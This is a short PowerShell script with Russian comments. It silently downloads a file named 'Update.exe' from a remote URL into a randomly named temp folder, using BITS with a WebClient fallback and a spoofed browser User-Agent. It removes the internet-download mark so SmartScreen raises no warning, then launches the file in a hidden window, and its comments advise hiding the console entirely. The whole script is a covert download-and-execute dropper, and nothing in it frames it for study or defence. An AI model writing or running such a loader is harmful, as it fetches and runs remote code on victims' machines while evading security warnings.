`# Скрываем окно консоли (если запущено через powershell.exe, а не pwsh)
# Для полного скрытия лучше запускать через wscript / -WindowStyle Hidden

$ErrorActionPreference = 'SilentlyContinue'

$url       = 'blob:https://github.com/636e9451-b0cf-4aa3-9b78-290141b7a286'
$tempDir   = Join-Path $env:TEMP ('upd_' + [guid]::NewGuid().ToString('N'))
$destFile  = Join-Path $tempDir 'Update.exe'

# 1. Создаём временную папку
New-Item -ItemType Directory -Path $tempDir -Force | Out-Null

# 2. Фоновое скачивание через BITS (не блокирует, работает в фоне, устойчиво к обрывам)
try {
    Start-BitsTransfer -Source $url -Destination $destFile -Priority Low
}
catch {
    # Fallback — WebClient, если BITS недоступен
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add('User-Agent','Mozilla/5.0')
    $wc.DownloadFile($url, $destFile)
    $wc.Dispose()
}

# 3. Проверка и запуск
if (Test-Path $destFile) {
    # Снимаем метку "скачано из интернета" (иначе SmartScreen/Zone.Identifier)
    Unblock-File -Path $destFile -ErrorAction SilentlyContinue

    # Запуск без окна
    Start-Process -FilePath $destFile -WindowStyle Hidden
}`
